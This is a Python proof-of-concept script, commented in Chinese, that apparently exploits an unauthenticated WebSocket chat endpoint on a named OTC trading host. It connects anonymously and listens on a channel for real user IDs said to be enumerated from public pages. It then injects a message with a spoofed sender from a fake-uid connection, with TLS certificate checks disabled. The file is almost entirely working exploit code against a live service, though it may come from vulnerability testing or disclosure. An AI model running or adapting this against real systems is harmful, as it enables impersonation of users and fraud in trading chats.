#!/usr/bin/env python3
# 依赖: pip install websocket-client
# 判据: 匿名握手 101 + 订阅者收到注入帧且 from 被原样保留 -> 未授权注入成立
import base64, json, ssl, threading, time
import websocket

HOST = "ws2.greeng.vip"
VICTIM_FROM, VICTIM_TO = "34296130", "33259703"   # 从公开页面/接口枚举到的真实 uid 对
FAKE_FROM, FAKE_TO = "90000001", "90000002"        # 攻击者随便写的 uid 对（证明与房间无关）

def path(a, b): return base64.b64encode((a + b).encode()).decode()

def make(url, tag):
    def on_open(ws): print(f"[{tag}] open")
    def on_message(ws, m): print(f"[{tag}] RECV {m}")
    def on_error(ws, e): print(f"[{tag}] err {e}")
    def on_close(ws, c, m): print(f"[{tag}] close {c} {m}")
    return websocket.WebSocketApp(url, on_open=on_open, on_message=on_message,
                                  on_error=on_error, on_close=on_close)

def run(url, tag):
    threading.Thread(target=lambda: make(url, tag).run_forever(
        sslopt={"cert_reqs": ssl.CERT_NONE}), daemon=True).start()

victim = f"wss://{HOST}/otc-chat/chatServer/{path(VICTIM_FROM, VICTIM_TO)}"
fake   = f"wss://{HOST}/otc-chat/chatServer/{path(FAKE_FROM, FAKE_TO)}"
run(victim, "VICTIM")
time.sleep(3)
run(fake, "ATTACKER")
time.sleep(5)

# 攻击者用"假 uid 对"的连接，发一条 from/to 写真实 uid 对的帧
import websocket as w
att = w.create_connection(fake, sslopt={"cert_reqs": ssl.CERT_NONE})
att.send(json.dumps({"chatId": "", "message": {
    "content": "ARTEX-INJECT-TEST", "from": VICTIM_FROM, "to": VICTIM_TO,
    "orderId": 0, "time": int(time.time() * 1000), "contentType": "1"
}, "type": "message"}))
time.sleep(5)
att.close()
